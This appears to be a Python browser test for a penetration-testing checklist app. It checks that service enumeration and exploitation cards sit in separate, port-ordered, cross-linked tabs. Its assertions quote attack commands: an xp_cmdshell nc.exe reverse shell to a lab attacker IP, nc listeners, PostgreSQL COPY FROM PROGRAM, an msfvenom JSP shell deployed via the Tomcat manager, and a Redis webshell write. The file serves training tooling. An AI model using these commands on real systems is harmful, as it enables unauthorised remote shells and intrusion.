# Enumeration and exploitation are separate cards in separate tabs, paired by
# port order and cross-linked both ways. Checks the split held after the
# un-merge: no card carries an embedded attack stage, every exploitation card
# has an enumeration card behind it, the two tabs read in the same order, and
# both are shared into the AD set in the right place.
import sys, os
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from pw import atlas, Checks

ENUM = 'Standalone: Service Enumeration'
EXPL = 'Standalone: Service Exploitation'
chk = Checks()

with atlas() as (page, js, qsa, texts, attrs, errors):
    js("""state={version:2,active:0,workspaces:[{...fresh('ERA'),target:'192.168.119.96',attacker:'192.168.45.173',
          ports:[{port:'135',open:true},{port:'139',open:true},{port:'445',open:true},
                 {port:'1433',open:true},{port:'2049',open:true},{port:'3306',open:true},
                 {port:'5432',open:true},{port:'5985',open:true},{port:'6379',open:true},
                 {port:'8080',open:true}]}],
          loot:{creds:[],flags:[]},domainChecks:{},credVal:{}};
          indexTaskScope();save();fields();renderAll();""")
    page.wait_for_timeout(1200)

    en = js("return data.filter(i=>i.phase===arguments[0])", ENUM)
    ex = js("return data.filter(i=>i.phase===arguments[0])", EXPL)
    chk('exploitation is its own tab again', len(ex) >= 22, f'{len(ex)} cards')
    chk('no card still carries an embedded attack stage',
        not [c['id'] for c in en + ex if c.get('attack')])
    chk('each exploitation card has a status of its own',
        all(c.get('decision') for c in ex))

    def ports(cards):
        return [min(int(p) for p in c['ports']) for c in cards if c.get('ports')]
    chk('enumeration is listed in numerical port order',
        ports(en) == sorted(ports(en)), str(ports(en)))
    chk('exploitation is listed in numerical port order',
        ports(ex) == sorted(ports(ex)), str(ports(ex)))
    chk('the always-relevant cards still lead the enumeration tab',
        [c['id'] for c in en[:3]] == ['v6-exp-intro', 'v3-enum-nxcplus', 'v3-sa-14e'],
        str([c['id'] for c in en[:3]]))
    chk('111 and 135 are still separate services',
        {c['id'] for c in en} >= {'v6-svc-rpcbind', 'v3-sa-11'})
    chk('work order is a field, not implied by position',
        all(c.get('priority') for c in en) and all(c.get('priority') for c in ex))

    fwd = {c['id']: [s['id'] for s in c.get('seeAlso', []) if s['id'].startswith('v6-exp-')]
           for c in en}
    back = {c['id']: [s['id'] for s in c.get('seeAlso', [])] for c in ex}
    linked = [e for v in fwd.values() for e in v]
    chk('every exploitation card is linked from its enumeration card',
        {c['id'] for c in ex} <= set(linked),
        str(sorted({c['id'] for c in ex} - set(linked))))
    chk('and links back to it', all(any(b in fwd for b in back[c['id']]) for c in ex))
    chk('the two tabs run in the same order',
        [e for e in linked if e in {c['id'] for c in ex}]
        == [c['id'] for c in ex if c['id'] in linked])
    chk('an exploitation card folds with the box exactly like its service card',
        all(c['ports'] == next(x['ports'] for x in en if x['id'] == back[c['id']][0])
            for c in ex))

    sa = attrs('#tab-group-standalone .tab-btn', 'title')
    ad = attrs('#tab-group-ad .tab-btn', 'title')
    chk('both tabs are under Standalone Machines', ENUM in sa and EXPL in sa, str(sa))
    chk('both are shared into the AD set', ENUM in ad and EXPL in ad, str(ad))
    chk('and still sit before Domain Escalation',
        ad.index(EXPL) < ad.index('AD Set: 9 Domain Takeover'),
        str([t.split(': ')[-1] for t in ad]))

    # The larger service cards should show one observed route at a time.
    for cid, chosen, present, absent in [
        ('v6-exp-smb', 'Admin reported', 'impacket-psexec', 'smb-vuln-ms17-010'),
        ('v6-exp-mysql', 'Write webroot', 'INTO OUTFILE', 'hydra -C'),
        ('v6-exp-redis', 'Read keys', '--scan --pattern', 'config set dbfilename s.php'),
        ('v6-exp-nfs', 'root_squash', 'grep -r -n', 'chmod 4755'),
        ('v6-exp-postgres', 'No login', 'hydra -C', 'COPY c FROM PROGRAM'),
    ]:
        js("jumpToCard(arguments[0])", cid)
        card = f'.task-card[data-id="{cid}"]'
        js(f"[...document.querySelectorAll('{card} .access-chip')].find(b=>b.textContent===arguments[0]).click()", chosen)
        visible = js(f"return [...document.querySelectorAll('{card} .cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>b.querySelector('.cmd-code')?.textContent||'').join('\\n')")
        chk(f'{cid}: {chosen} shows its route and hides unrelated work', present in visible and absent not in visible, visible[:500])

    for cid, chosen, steps in [
        ('v6-exp-mssql', '1 · Sysadmin', ['xp_cmdshell whoami', 'rlwrap nc -lvnp 4445',
                                         'upload /usr/share/windows-binaries/nc.exe',
                                         'xp_cmdshell C:\\Users\\Public\\nc.exe 192.168.45.173 4445 -e cmd.exe']),
        ('v6-exp-postgres', 'Program execution', ["COPY atlas_cmd FROM PROGRAM 'id'", 'rlwrap nc -lvnp 4444',
                                                   'COPY (SELECT']),
        ('v6-exp-tomcat', 'Manager access', ['msfvenom -p java/jsp_shell_reverse_tcp',
                                             'manager/text/deploy', 'rlwrap nc -lvnp 4444', '/rev/']),
    ]:
        js("jumpToCard(arguments[0])", cid)
        card = f'.task-card[data-id="{cid}"]'
        js(f"[...document.querySelectorAll('{card} .access-chip')].find(b=>b.textContent===arguments[0]).click()", chosen)
        visible = js(f"return [...document.querySelectorAll('{card} .cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>b.querySelector('.cmd-code')?.textContent||'').join('\\n')")
        positions = [visible.find(step) for step in steps]
        chk(f'{cid}: proof, listener and callback appear in order', all(p >= 0 for p in positions)
            and positions == sorted(positions), str(positions) + ' :: ' + visible[:500])
    # MSSqlPwner's exec takes ONE argument and silently drops the rest, so a
    # command with spaces must be quoted or the callback runs without its address.
    ex = js("return data.find(i=>i.id==='v6-exp-mssql').alternatives.map(a=>a.cmd).filter(c=>/^exec\\s/.test(c))")
    chk('MSSqlPwner exec lines quote the whole command', bool(ex) and all(c.startswith('exec "') and c.endswith('"') for c in ex), str(ex))
    chk('no JS errors', not errors, str(errors))

chk.finish()
